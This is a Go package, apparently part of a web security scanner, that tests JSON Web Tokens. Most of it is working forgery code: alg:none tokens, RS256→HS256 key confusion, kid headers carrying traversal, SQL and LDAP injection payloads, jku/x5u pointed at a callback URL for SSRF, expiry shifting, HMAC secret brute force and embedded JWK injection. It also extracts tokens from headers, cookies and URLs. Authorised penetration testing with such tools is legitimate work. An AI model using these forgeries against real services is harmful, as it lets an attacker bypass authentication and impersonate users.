// Package jwt tests JSON Web Tokens: alg:none, RS256→HS256 key confusion, kid
// injection, jku/x5u SSRF (with an OOB callback), exp/nbf manipulation, weak
// secret brute force and embedded JWK header injection. It works on tokens
// found in Authorization headers, cookies and URL parameters.
package jwt

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// ATTACK techniques reported with JWT findings.
const (
	ATTACKValidAccounts = "T1078"
	ATTACKForgeWebCreds = "T1606.001"
)

// Finding is one JWT weakness.
type Finding struct {
	Check    string   `json:"check"`
	Severity string   `json:"severity"`
	Summary  string   `json:"summary"`
	Evidence string   `json:"evidence,omitempty"`
	ATTACK   []string `json:"attack"`
}

// Token is a decoded compact JWS.
type Token struct {
	Raw          string
	Header       map[string]any
	Claims       map[string]any
	Signature    []byte
	SigningInput string
}

// Parse decodes a compact JWT without verifying it.
func Parse(raw string) (*Token, error) {
	raw = strings.TrimSpace(raw)
	parts := strings.Split(raw, ".")
	if len(parts) != 3 {
		return nil, fmt.Errorf("jwt: expected 3 segments, got %d", len(parts))
	}
	hb, err := b64(parts[0])
	if err != nil {
		return nil, fmt.Errorf("jwt: header: %w", err)
	}
	cb, err := b64(parts[1])
	if err != nil {
		return nil, fmt.Errorf("jwt: claims: %w", err)
	}
	sig, err := b64(parts[2])
	if err != nil {
		return nil, fmt.Errorf("jwt: signature: %w", err)
	}
	t := &Token{Raw: raw, Signature: sig, SigningInput: parts[0] + "." + parts[1]}
	if err := json.Unmarshal(hb, &t.Header); err != nil {
		return nil, fmt.Errorf("jwt: header json: %w", err)
	}
	if err := json.Unmarshal(cb, &t.Claims); err != nil {
		return nil, fmt.Errorf("jwt: claims json: %w", err)
	}
	return t, nil
}

func b64(s string) ([]byte, error) {
	return base64.RawURLEncoding.DecodeString(strings.TrimRight(s, "="))
}

func enc(v any) string {
	b, _ := json.Marshal(v)
	return base64.RawURLEncoding.EncodeToString(b)
}

// Alg returns the header alg value.
func (t *Token) Alg() string {
	if t == nil || t.Header == nil {
		return ""
	}
	s, _ := t.Header["alg"].(string)
	return s
}

// DetectAlgNone reports whether the token declares alg:none.
func DetectAlgNone(raw string) (bool, *Token, error) {
	t, err := Parse(raw)
	if err != nil {
		return false, nil, err
	}
	return strings.EqualFold(t.Alg(), "none"), t, nil
}

// ForgeAlgNone returns a token with alg:none and an empty signature.
func ForgeAlgNone(t *Token) (string, error) {
	if t == nil {
		return "", fmt.Errorf("jwt: nil token")
	}
	h := clone(t.Header)
	h["alg"] = "none"
	return enc(h) + "." + enc(t.Claims) + ".", nil
}

// KeyConfusion forges an HS256 token signed with the server's public key bytes,
// the classic RS256→HS256 confusion.
func KeyConfusion(t *Token, publicKey []byte) (string, error) {
	if t == nil || len(publicKey) == 0 {
		return "", fmt.Errorf("jwt: token and public key required")
	}
	h := clone(t.Header)
	h["alg"] = "HS256"
	input := enc(h) + "." + enc(t.Claims)
	mac := hmac.New(sha256.New, publicKey)
	mac.Write([]byte(input))
	return input + "." + base64.RawURLEncoding.EncodeToString(mac.Sum(nil)), nil
}

// KidInjection returns tokens whose kid carries traversal, SQL and LDAP probes.
func KidInjection(t *Token, payloads ...string) ([]string, error) {
	if t == nil {
		return nil, fmt.Errorf("jwt: nil token")
	}
	if len(payloads) == 0 {
		payloads = []string{"../../../../dev/null", "' OR 1=1--", "*)(uid=*))(|(uid=*", "/etc/passwd"}
	}
	var out []string
	for _, p := range payloads {
		h := clone(t.Header)
		h["kid"] = p
		h["alg"] = "HS256"
		input := enc(h) + "." + enc(t.Claims)
		mac := hmac.New(sha256.New, []byte(p))
		mac.Write([]byte(input))
		out = append(out, input+"."+base64.RawURLEncoding.EncodeToString(mac.Sum(nil)))
	}
	return out, nil
}

// JKUX5U points the token's jku/x5u at callbackURL for OOB detection.
func JKUX5U(t *Token, callbackURL string) (string, error) {
	if t == nil {
		return "", fmt.Errorf("jwt: nil token")
	}
	h := clone(t.Header)
	h["jku"] = callbackURL
	h["x5u"] = callbackURL
	return enc(h) + "." + enc(t.Claims) + ".", nil
}

// ClockSkew shifts exp/nbf by delta to probe clock-skew tolerance.
func ClockSkew(t *Token, delta time.Duration) (string, error) {
	if t == nil {
		return "", fmt.Errorf("jwt: nil token")
	}
	c := clone(t.Claims)
	shift := int64(delta.Seconds())
	if v, ok := num(c["exp"]); ok {
		c["exp"] = v + shift
	}
	if v, ok := num(c["nbf"]); ok {
		c["nbf"] = v - shift
	}
	return enc(t.Header) + "." + enc(c) + ".", nil
}

// WeakSecret brute-forces HMAC secrets from a wordlist.
func WeakSecret(t *Token, wordlist []string) (string, bool) {
	if t == nil {
		return "", false
	}
	for _, secret := range wordlist {
		mac := hmac.New(sha256.New, []byte(secret))
		mac.Write([]byte(t.SigningInput))
		if hmac.Equal(mac.Sum(nil), t.Signature) {
			return secret, true
		}
	}
	return "", false
}

// EmbeddedJWK injects a symmetric JWK into the header.
func EmbeddedJWK(t *Token, kty, k string) (string, error) {
	if t == nil {
		return "", fmt.Errorf("jwt: nil token")
	}
	h := clone(t.Header)
	h["jwk"] = map[string]any{"kty": kty, "k": k}
	return enc(h) + "." + enc(t.Claims) + ".", nil
}

// ExtractTokens pulls JWTs from Authorization headers, cookies and the URL.
func ExtractTokens(h http.Header, cookies []*http.Cookie, rawURL string) []string {
	var out []string
	for _, key := range []string{"Authorization", "X-Auth-Token", "Token"} {
		if v := h.Get(key); v != "" {
			out = append(out, strings.TrimSpace(strings.TrimPrefix(v, "Bearer ")))
		}
	}
	for _, c := range cookies {
		if looksJWT(c.Value) {
			out = append(out, c.Value)
		}
	}
	if u, err := url.Parse(rawURL); err == nil {
		for _, vals := range u.Query() {
			for _, v := range vals {
				if looksJWT(v) {
					out = append(out, v)
				}
			}
		}
	}
	return dedupe(out)
}

func looksJWT(s string) bool { return strings.Count(s, ".") == 2 && len(s) > 20 }

// Analyze runs the static checks on one token.
func Analyze(raw string) []Finding {
	t, err := Parse(raw)
	if err != nil {
		return []Finding{{Check: "parse", Severity: "info", Summary: err.Error(), ATTACK: []string{ATTACKValidAccounts}}}
	}
	var out []Finding
	attack := []string{ATTACKValidAccounts, ATTACKForgeWebCreds}
	if strings.EqualFold(t.Alg(), "none") {
		out = append(out, Finding{Check: "alg_none", Severity: "critical", Summary: "Token uses alg:none; the server must reject unsigned tokens.", Evidence: t.Alg(), ATTACK: attack})
	}
	if _, ok := t.Claims["exp"]; !ok {
		out = append(out, Finding{Check: "missing_exp", Severity: "medium", Summary: "Token has no exp claim.", ATTACK: attack})
	}
	if _, ok := t.Header["kid"]; ok {
		out = append(out, Finding{Check: "kid_present", Severity: "low", Summary: "Token uses a kid header; test kid injection.", ATTACK: attack})
	}
	if _, ok := t.Header["jku"]; ok {
		out = append(out, Finding{Check: "jku_present", Severity: "high", Summary: "Token uses jku; test SSRF/OOB.", ATTACK: attack})
	}
	if _, ok := t.Header["x5u"]; ok {
		out = append(out, Finding{Check: "x5u_present", Severity: "high", Summary: "Token uses x5u; test SSRF/OOB.", ATTACK: attack})
	}
	return out
}

func clone(m map[string]any) map[string]any {
	out := make(map[string]any, len(m))
	for k, v := range m {
		out[k] = v
	}
	return out
}

func num(v any) (int64, bool) {
	switch n := v.(type) {
	case float64:
		return int64(n), true
	case int64:
		return n, true
	case json.Number:
		i, err := n.Int64()
		return i, err == nil
	}
	return 0, false
}

func dedupe(in []string) []string {
	seen := map[string]bool{}
	var out []string
	for _, s := range in {
		if s != "" && !seen[s] {
			seen[s] = true
			out = append(out, s)
		}
	}
	return out
}
